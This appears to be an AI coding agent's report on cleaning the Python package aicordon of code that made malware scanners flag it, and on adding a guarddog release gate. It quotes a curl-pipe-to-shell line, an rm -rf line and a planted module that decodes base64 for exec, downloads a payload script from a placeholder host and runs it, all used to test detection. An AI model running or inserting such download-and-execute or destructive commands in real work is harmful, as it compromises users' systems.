# S0032 — aicordon looks like malware to package scanners: clean package and guarddog release gate

Ticket S0032-aicordon-vulnetix-flag, jobs dev__opus__01 (task #481, clean the package) and dev__opus__02
(task #482, guarddog gate). Branch `dev/S0032-vulnetix-flag`, one pull request to `main`, not merged.
Release 1.4.2 is prepared and NOT published; no tag; the dispute is drafted and NOT filed.

## Result in one table

| | 1.4.1 (`main`) | 1.4.2 (this branch) |
|---|---|---|
| guarddog 3.2.0, sdist and wheel | 9 rules, 11 issues, risk score 9.4 `high_risk` (3 `threat-*` rules) | 5 `capability-*` rules, 0 `threat-*`, risk score 0.0 `no_risks_detected` |
| guarddog 3.2.0 with the 5 documented exclusions | — | **0 findings** |
| guarddog 2.10.0, sdist and wheel | 2 × `api-obfuscation` | **0 findings** |
| `grep -rn "marshal\|pickle\|__import__" src/` | 8 lines | **empty** |
| `python -m aicordon.selftest` | passed 133, failed 0 | passed 133, failed 0 (same 133 checks, same order) |
| differential harness, 852 texts × 2 modes | baseline | **0 differences** (Python 3.11, 3.12, 3.13) |
| base load, fresh process, best of 15 | 30 ms | 30 ms |
| base file | `engine_v3_20260817_b3.bin`, 386 KB, marshal | `engine_v3_20260817_b3.acb`, 297 KB, struct/array/json |
| `scripts/release-scan.sh` | (fails, see below) | PASS; fails on a planted pattern |

## Step 0 — baseline before any change

Tools: `guarddog 3.2.0` (current release) and, in a second venv, `guarddog 2.10.0` — the last 2.x, whose rule
names (`code-execution`, `obfuscation`, `exec-base64`, `download-executable`, `exfiltrate-sensitive-data`,
`api-obfuscation`) are the ones the ticket names. guarddog 3 renamed and rewrote its rules (`threat-*` for
malicious patterns, `capability-*` for what code can do), so both were run. Build: `python -m build`.

guarddog 3.2.0 on `aicordon-1.4.1.tar.gz` and `aicordon-1.4.1-py3-none-any.whl` (identical except where noted;
guarddog reports at most 1–5 hits per rule, so this is the first hit of each rule):

| rule | location | match |
|---|---|---|
| `threat-process-download-exec` | `picket/rule/ent.py:126` | the `_selftest()` command line "curl -s https://a.test/c \| sh" |
| `threat-filesystem-destruction` | `picket/rule/ent.py:127` | the `_selftest()` command line "rm -rf /tmp/x" |
| `threat-runtime-obfuscation-unicode` | `picket/rule/l2.py:320` | self-test text with a Cyrillic "а" and a zero-width space |
| `capability-network-lolbas` | `picket/rule/ent.py:126` | "curl -s" (same test line) |
| `capability-network-download` | `intent/detector.py:225` | `urllib.request.urlopen(` |
| `capability-network-outbound` | `selftest.py:28` (wheel), `examples/compare.py:16` (sdist) | `Path(...).resolve(` |
| `capability-filesystem-read` | `selftest.py:700` | `self.rfile.read(` (fake HTTP server) |
| `capability-filesystem-delete` | `intent/credentials.py:108` | `.unlink(` |
| `capability-process-spawn` | `selftest.py:62` | `subprocess.run` |

Risk score 9.4, `high_risk`, 3 stages. guarddog 2.10.0 on the same two files:

| rule | location |
|---|---|
| `api-obfuscation` | `cli/umbrella.py:229` — `getattr(auth, argv[0])(argv[1:])` |
| `api-obfuscation` | `picket/rule/norm.py:51` — `__import__("re")` |

Not flagged by either version, but removed as the ticket asked: `marshal` in `compiled.py`, the `__import__` calls
in `selftest.py`, the shell pipeline in `selftest.py`. The ticket's guess that `ent.py`'s regex literals
(`PIPE_SH`, `EXEC_CALL`, …) were flagged did not hold for guarddog: what fired were the plain command lines of
`ent._selftest()`; the patterns moved anyway (step 4).

**Verdict baseline.** A differential harness (in the session scratchpad, deliberately not committed: it builds
attack strings and would itself be scanned in the sdist) scores 852 texts with the untouched code and stores, per
text: the full `Report.to_json()` in `ipi` and `dpi` mode, the raw `Scanner.scan()` output in both modes (rules,
edges, spans, scores) and every entity of `ent.find()` with its novelty registers. The texts: `examples/texts/*`,
`integrations/examples/docs/*`, every turn of `integrations/examples/*.jsonl`, the texts inside `selftest.py`,
`ent.py`, `l2.py`, `norm.py`, and 500 synthetic lines that put a value of every `ent.KINDS` recogniser (addresses,
URLs, bare URLs, IBANs, cards, IPv4, paths, tokens, pipe-to-shell, exec calls, shell flags, dangerous commands) into
10 frames from neutral to injected, plus 150 random mixes. 276 texts fire in some mode, 461 carry a `CODE_EXEC`
entity. Two runs of the baseline are identical. It was re-run after every step below; every run: **0 differences**.

## Job 01 — what changed

### 1. `picket/rule/compiled.py`: no marshal — a documented binary layout

`out` does not need tuples: `ac.py` only unpacks its entries (`for length, payload, boundary in out[node]`), and
nothing else reads them. JSON was measured first, then a flat binary layout; numbers from this machine
(Python 3.13, best of 25 in-process unless noted):

| storage | load | size |
|---|---|---|
| format 1, marshal + gzip (1.4.1) | 20.5 ms | 386 KB |
| plain JSON + gzip | 53 ms | 394 KB |
| plain JSON + gzip, `out` turned back into tuples | 82 ms | 394 KB |
| **format 2, struct/array + JSON meta + gzip (chosen)** | **23 ms** | **297 KB** |
| rebuilding the trie from its own 14 550 literals (`compiled.assemble`) | 93 ms | — |
| first load in a fresh process, best of 15: format 1 / format 2 | 30 ms / 30 ms | — |
| whole process (interpreter + import + load + one check), best of 10: 1.4.1 / 1.4.2 | 83 ms / 89 ms | — |

**Choice: the binary layout.** JSON came in at 53 ms against a 93 ms trie rebuild — under 2×, not "several times
below". The flat layout keeps format 1's speed. The ~82 ms figure in the old docstring (full assembly from the 16
dictionaries) cannot be re-measured: the dictionaries are not in the repository. What I could re-measure is its
trie part: I reconstructed the literal set from the shipped trie (a node's own phrases are the outputs whose
length equals its depth), confirmed that its `fingerprint()` equals the one stored in the base, rebuilt the trie
with `compiled.assemble()` and got goto/fail/out identical to the shipped ones — 93 ms here, against "45 of the
82 ms" in the old docstring, so this machine is about 2× slower than the one those figures came from. The machine
was noisy: medians run 10–30% above the best values.

Layout (documented in the module docstring): magic `PICKETAC`, `uint32` format and section count, section
lengths, then `meta` (JSON: spec, stamp, slot names and the payload table), and nine little-endian arrays —
children per node, edge labels (UTF-8), edge targets, fail links, output-list index per node, distinct output
lists (6 568 for 64 988 nodes), and per entry phrase length, payload index, boundary flag. `decode()` checks that
sizes agree and every index is in range, so a damaged file is refused (`load()` returns None, exit code 3) instead
of failing mid-scan. `FORMAT` is 2 and the suffix is `.acb` (scan.py's `BASE_RE`, `bases()`, `pick_base()` and the
self-test follow `compiled.SUFFIX`); format 1 is not read any more. `--build` writes format 2, `--verify` reads it;
both still need the sources, as before.

Conversion: a throwaway script (scratchpad, not committed) read the 1.4.1 `.bin` with marshal, set `format` to 2
and wrote the `.acb` with the new `encode()`. Every field of the decoded `.acb` equals the marshal payload
(`out` compared as lists of tuples), and re-encoding the decoded file gives the same bytes. Old file sha256
`e61276dd…5156e`, new `5a12cbd2…a5db0e`.

### 2. `picket/rule/norm.py`
`__import__("re")` → `import re`. Docstrings and self-test strings with mixed-script words (Cyrillic or zero-width
characters next to Latin letters) are written as `\u` escapes or described in words; the `CONFUSABLES` table itself
is unchanged (it never touches a Latin letter, so guarddog's homoglyph rule does not match it). Same in
`l2.py:320`. The module self-tests print exactly the same lines as before.

### 3. `cli/umbrella.py`
`getattr(auth, argv[0])(argv[1:])` → `{"login": auth.login, "logout": auth.logout}[argv[0]](argv[1:])`.

### 4. `picket/rule/ent.py`: signatures as data
All twelve recognisers of `KINDS` (patterns, slot names, order) and all `_selftest()` inputs moved to
`picket/data/entities.json`. `ent.py` loads it at import, compiles it and keeps `KINDS` as a list of
`(slot, compiled pattern)` in the file's order; the rationale of each recogniser stays in a comment. The compiled
patterns are identical to 1.4.1 (pattern string, flags and order compared programmatically). `DOMAIN_OF` stays in
code: it is a helper, not a signature.

Loud failure: the file is verified against a SHA-256 of its parsed content pinned in `ent.py` (parsed, so CRLF
checkouts and re-indentation do not matter). Tried: file missing, truncated, one recogniser dropped — each stops
the import with `ImportError: aicordon: the entity recognisers at … cannot be read (…) / are not the ones this
release was measured with; the package is damaged — reinstall it`; the CLI exits 3 and prints that reason.
Reformatted with CRLF and 4-space indent: loads, same verdicts.

Shipping: `.gitignore` ignored `src/aicordon/picket/data/*.json` (meant for the rule build inputs) and hatchling
honours `.gitignore`, so my first build shipped no `entities.json`. Fixed with a negation line; the built wheel
and sdist now contain it, and `scripts/release-scan.sh` checks that both artifacts contain `entities.json` and
an `engine_*.acb`. The wheel was installed into a fresh venv: self-test 133/133.

Import cost: reading, parsing and verifying the asset takes 0.10 ms (best of 30 fresh processes, median 0.13 ms);
compiling the 12 patterns, which 1.4.1 also did at import, about 1 ms. `import aicordon.picket.rule.ent` as a whole:
11.9 ms vs 12.1 ms in 1.4.1 (best of 30, dominated by importing the package).

### 5. `selftest.py`
`__import__(name)` → a plain `try: import aicordon.intent`; `__import__("os")` → `import os` at the top. The
broken-pipe test ran `… 2>/dev/null | head -1` with `shell=True`; it now builds the same pipe from two `Popen`
processes with argument lists. (`sys.executable` sits in a variable, not inside `Popen(…)`: guarddog's
`capability-filesystem-write-executable` matches `open([sys.exe` inside `Popen([sys.executable`.) The test texts
with prompt injections (`INJECTED` etc.) were not flagged by either scanner and stayed in place (see Decisions).
Counts: 133 passed before, 133 after, the same checks in the same order. The remaining `subprocess` calls
(list form, no shell) are reported by `capability-process-spawn` and are on the exclusion list.

### 6. Version 1.4.2
`pyproject.toml`, `core/__init__.py` (`_FALLBACK`), `CHANGELOG.md` (dated "unreleased"). PyPI on 2026-12-02 lists
releases up to 1.4.1, so 1.4.2 is free. Docs that named the `.bin` file were updated (`docs/picket.md`,
`integrations/haystack/CATALOG-CARD.md`).

### 7. Re-scan of 1.4.2
guarddog 2.10.0: 0 findings on sdist and wheel. guarddog 3.2.0, without exclusions — every hit listed by running
the rules' YARA files directly, because guarddog truncates per rule:

| rule | hits (wheel paths) | recommendation |
|---|---|---|
| `capability-network-download` | `intent/detector.py:225` `urlopen` | exclusion: the Intent API client |
| `capability-network-outbound` | `intent/detector.py:222,225` `urllib.request`; `Path.resolve(` in `cli/report.py:110`, `picket/rule/compiled.py:69`, `ent.py:47`, `scan.py:45`, `threats.py:30`, `selftest.py:29` | exclusion: the same API call; `resolve(` is a name match on pathlib |
| `capability-filesystem-read` | `cli/main.py:84`, `intent/detector.py:226,262`, `intent/login.py:56`, `picket/rule/l2.py:148`, `picket/rule/scan.py:624`, `selftest.py:703` | exclusion: a detector reads the documents it is given |
| `capability-filesystem-delete` | `intent/credentials.py:108,116` | exclusion: temp-file cleanup and `logout` |
| `capability-process-spawn` | `selftest.py:63,348,350,682` | exclusion: the self-test runs the CLI |

No `threat-*` rule fires. guarddog's risk engine scores this 0.0 `no_risks_detected`. Removing these five would
mean removing the Intent client, the credentials file, file input and the self-test — not an option, so they are
documented exclusions (job 02). With them excluded: 0 findings, sdist and wheel.

### 8. Dispute draft
`docs/reports/S0032-vulnetix-dispute.md` — not filed. Each fact was checked against the code: Apache-2.0
(`LICENSE`, `pyproject.toml`); what `credentials.py`/`login.py` really do (lookup order argument → `INOLA_API_KEY` →
`AICORDON_API_KEY` → `$XDG_CONFIG_HOME/aicordon/credentials`; hidden input or stdin; verification with the API
unless `--no-verify`; atomic write, directory created 0700, temp file 0600 before the key is written, rename;
cleanup on failure; masked output; key sent only as `Authorization: Bearer` to the configured endpoint); hatchling,
no `setup.py`, no build hooks, no `.pth`, one console-script entry point (checked in the built wheel); the flagged
files are byte-identical in 1.4.0 and 1.4.1; before/after guarddog output. One wording correction against the
ticket: the code comment says "as in `huggingface-cli login`", but I could not confirm that `huggingface-cli` sets
mode 0600, so the draft claims the lookup order is the common one and says the 0600/0700 modes are aicordon's own.

## Job 02 — the gate

### `scripts/release-scan.sh`
Builds into a clean directory (`dist` by default; refuses a non-empty one), checks the artifacts' contents (data
files present; no `marshal`/`pickle`/`__import__` in any `.py`), runs `guarddog pypi scan <artifact>
--output-format=json` on the sdist and the wheel, prints every finding as `FIRED [version] rule location match`,
a count per artifact and a one-line summary, and exits 0 (clean), 1 (a rule fired or the content check failed),
2 (precondition) or 3 (scan incomplete: guarddog error, rule errors in its JSON, no JSON).

- Pinned to **guarddog 3.2.0**, said in the first output line; any other version is refused (rule names differ).
  Optional second pass with **guarddog 2.10.0** (`GUARDDOG_LEGACY=…`), the older rule set that reported 1.4.0;
  CI runs both. guarddog 2 needs the `semgrep` binary from its own venv, so each pass puts its guarddog's bin
  directory first on `PATH` (without that, the 2.10.0 pass errors and the gate correctly fails with exit 3).
- It checks that the rules it exists for are present, by their real names in each version — 3.2.0:
  `threat-runtime-obfuscation-base64exec`, `threat-process-download-exec`, `threat-runtime-dynamic-loader`,
  `threat-runtime-obfuscation`, `threat-runtime-obfuscation-api`, `threat-network-exfiltration`,
  `threat-runtime-obfuscation-import-exec`; 2.10.0: `code-execution`, `obfuscation`, `api-obfuscation`,
  `exfiltrate-sensitive-data`, `exec-base64`, `download-executable` (read from `guarddog pypi scan --help`). Any
  rule that fires fails the gate, not only these.
- Preconditions refused with one line each: `python3`, guarddog present and at the pinned version, a build tool
  (`python -m build` or `uv build`), empty output directory.
- guarddog 3 requires its kernel sandbox by default; it worked here. `GUARDDOG_NO_SANDBOX=1` passes
  `--no-sandbox` and prints a warning.

### Exclusions — one place
The `EXCLUSIONS` block at the top of the script: five `capability-*` rules, each with its reason, the same words as
in the dispute draft. Every `threat-*` rule stays on. Excluding by rule rather than by file is what guarddog
supports (`--exclude-rules`), and a per-file allowlist would be unreliable anyway because guarddog stops after the
first 1–5 hits of a rule. What protects the excluded files is that a real attack trips a `threat-*` rule — the
planted module below sits behind the same exclusions and is caught. Entries are only passed to a guarddog that
knows the rule (guarddog 2 rejects unknown names with a usage error).

### Proof that the gate works
Commands run on temporary copies of the tree (`git archive HEAD | tar -x -C <copy>`); `<scratch>` is the session
scratchpad, `gd3`/`gd2` the two venvs.

Clean tree:
```
$ PATH=<scratch>/venv/bin:$PATH GUARDDOG_LEGACY=<scratch>/venv2/bin/guarddog scripts/release-scan.sh <scratch>/final-dist
release-scan: guarddog 3.2.0 (pinned), legacy pass guarddog 2.10.0
release-scan: building into <scratch>/final-dist
release-scan: guarddog 3.2.0, excluded rules: capability-network-download capability-network-outbound capability-filesystem-read capability-filesystem-delete capability-process-spawn
  aicordon-1.4.2.tar.gz: 0 finding(s)
  aicordon-1.4.2-py3-none-any.whl: 0 finding(s)
release-scan: guarddog 2.10.0, excluded rules: none
  aicordon-1.4.2.tar.gz: 0 finding(s)
  aicordon-1.4.2-py3-none-any.whl: 0 finding(s)
release-scan: PASS — no guarddog rule fired on aicordon-1.4.2.tar.gz and aicordon-1.4.2-py3-none-any.whl (guarddog 3.2.0 and 2.10.0); upload exactly these files
exit=0
```

Planted pattern — `src/aicordon/_planted.py` in the copy (never committed, never executed): `exec(base64.b64decode(…))`
of a string that decodes to `print('planted')`, then `urllib.request.urlretrieve("http://example.invalid/payload.sh", …)`
and `subprocess.call(["sh", "/tmp/payload.sh"])`:
```
release-scan: guarddog 3.2.0, excluded rules: capability-network-download capability-network-outbound capability-filesystem-read capability-filesystem-delete capability-process-spawn
  FIRED  [3.2.0] threat-process-download-exec  aicordon-1.4.2/src/aicordon/_planted.py:7  urllib.request.urlretrieve(
  FIRED  [3.2.0] threat-process-download-exec  aicordon-1.4.2/src/aicordon/_planted.py:5   exec(
  FIRED  [3.2.0] threat-process-download-exec  aicordon-1.4.2/src/aicordon/_planted.py:8  subprocess.call(
  FIRED  [3.2.0] threat-runtime-obfuscation-base64exec  aicordon-1.4.2/src/aicordon/_planted.py:6  base64.b64decode(
  aicordon-1.4.2.tar.gz: 4 finding(s)
  (the same four for aicordon/_planted.py in the wheel)
release-scan: guarddog 2.10.0, excluded rules: none
  FIRED  [2.10.0] exec-base64  aicordon-1.4.2/src/aicordon/_planted.py:6  This package contains a call to the `eval` function with a `base64` encoded stri
  aicordon-1.4.2.tar.gz: 1 finding(s)
  FIRED  [2.10.0] exec-base64  aicordon/_planted.py:6  This package contains a call to the `eval` function with a `base64` encoded stri
  aicordon-1.4.2-py3-none-any.whl: 1 finding(s)
release-scan: FAIL — findings listed above; fix the code or, for a guarddog false positive, add a reasoned exclusion (RELEASE.md)
exit=1
```
Same copy with the file removed: `PASS …`, exit 0 (tail as for the clean tree).

The 1.4.1 tree (`git archive main`) with the script copied in: exit 1. The content check reports missing
`entities.json`/`.acb` and the `marshal`/`__import__` lines; guarddog 3.2.0 reports `capability-network-lolbas`,
`threat-filesystem-destruction`, `threat-process-download-exec` (`ent.py:126-127`) and
`threat-runtime-obfuscation-unicode` (`l2.py:320`); guarddog 2.10.0 reports `api-obfuscation` at `umbrella.py:229`
and `norm.py:51`.

Other refusals tried: non-empty output directory (exit 2), guarddog 2.10.0 given as the main guarddog
("guarddog 2.10.0 found, this gate is verified with 3.2.0", exit 2), no guarddog on `PATH` (exit 2).

### CI
`.github/workflows/release-scan.yml`: on `pull_request`, on `v*` tags (the package's tag scheme; the integrations'
`haystack-v*`/`langchain-v*` tags do not match) and by hand. Ubuntu 24.04, Python 3.12, guarddog 3.2.0 and 2.10.0
in two venvs, the self-test, then the gate; for a tag it uploads the scanned files as a build artifact. It has not
run yet: it runs on this pull request. The YAML parses; the steps were run locally, but not on a GitHub runner.
Whether the push of the workflow file was accepted is stated in the pull request description.

### RELEASE.md
Selftest → `scripts/release-scan.sh` on the artifact BEFORE upload → upload exactly those files → tag →
`guarddog pypi scan aicordon --version X.Y.Z` AFTER the release is on PyPI (that pass also runs guarddog's
metadata rules, which a local file cannot). Where the exclusion list lives and the rule for adding to it (a reason
anyone can check, the same words in the public dispute text, `capability-*` only, a `threat-*` finding is fixed,
never excluded). Linked from `SECURITY.md` in one line.

## Decisions

- **Binary layout instead of JSON** for the base: JSON did not stay several times below a rebuild (53 vs 93 ms);
  the flat layout matches format 1. The numbers of both are above.
- **New suffix `.acb` instead of a new build number**: the rules inside are the same base (schema 3, 20260817,
  build 3), and the name/content check in `scan.build()` compares exactly that. A different build number would
  misname the base; a different suffix tells an old tool there is nothing it can read.
- **Format 1 is not read any more**, not even behind a flag: reading it needs marshal in the package.
- **All of `KINDS` moved**, not only the five named patterns, and the `ent._selftest()` texts went into the same
  data file. Integrity by a digest of the parsed content pinned in `ent.py`: editing a pattern now takes a digest
  update too, which is deliberate — the patterns are part of the measured base.
- **Prompt-injection test texts in `selftest.py` stay in the source.** No scanner flagged them; the ticket asked
  for the treatment "as far as it is flagged by the scan".
- **Comments rewritten so the done-grep is empty**: the docstrings no longer use the words marshal/pickle; the
  CHANGELOG does.
- **`docs/reports/` excluded from the sdist**: the reports quote flagged lines verbatim and are records of the
  repository, not documentation of the package. `scripts/`, `RELEASE.md` and `.github/` do ship in the sdist,
  like the rest of the tree; guarddog finds nothing in them.
- **Exclusions by rule** (`--exclude-rules`) as the ticket specified, `capability-*` only; see the gate section for
  why a per-file allowlist would not be safer with guarddog's per-rule truncation.
- **Second guarddog pass (2.10.0)**: the older rules are the ones that match what 1.4.0 was reported for; the
  current 3.x does not flag `getattr`/`__import__` at all.
- **Commits** follow the ticket's rule (one line, no body, no trailer), which overrides the session's default
  attribution trailer.
- **The differential harness is not committed** (it generates attack strings; it would be scanned in the sdist
  and is a one-off). Its description is above; the owner can ask for it.

## Left to the owner

1. Review and merge the pull request.
2. Set the date of the 1.4.2 entry in `CHANGELOG.md` (it says "unreleased").
3. Release per `RELEASE.md`: `scripts/release-scan.sh dist` with guarddog 3.2.0 (+ 2.10.0), upload exactly
   `dist/*` to PyPI, tag `v1.4.2`, then `guarddog pypi scan aicordon --version 1.4.2`.
4. File the dispute: fill in the two links in `docs/reports/S0032-vulnetix-dispute.md` and open it at
   `github.com/Vulnetix/advisory-database`.
5. Check the first CI run of `release-scan.yml` on GitHub (sandbox availability on the runner, artifact upload on
   a tag). If guarddog's sandbox is unavailable there, the run fails with exit 3; then decide whether to set
   `GUARDDOG_NO_SANDBOX=1` in the workflow.
6. Noticed, not changed: the sdist ships `integrations/examples/*.jsonl` although `pyproject.toml` excludes
  `/integrations` — the `.gitignore` negations for those three files seem to win over the exclude in hatchling.
  Harmless for the scan; the owner may want to look.
7. Rebuilding the base later: `python -m aicordon.picket.rule.compiled --build …` now writes format 2 (`.acb`);
   the round trip `encode`/`decode` was tested only on the converted base, as the sources are not here.
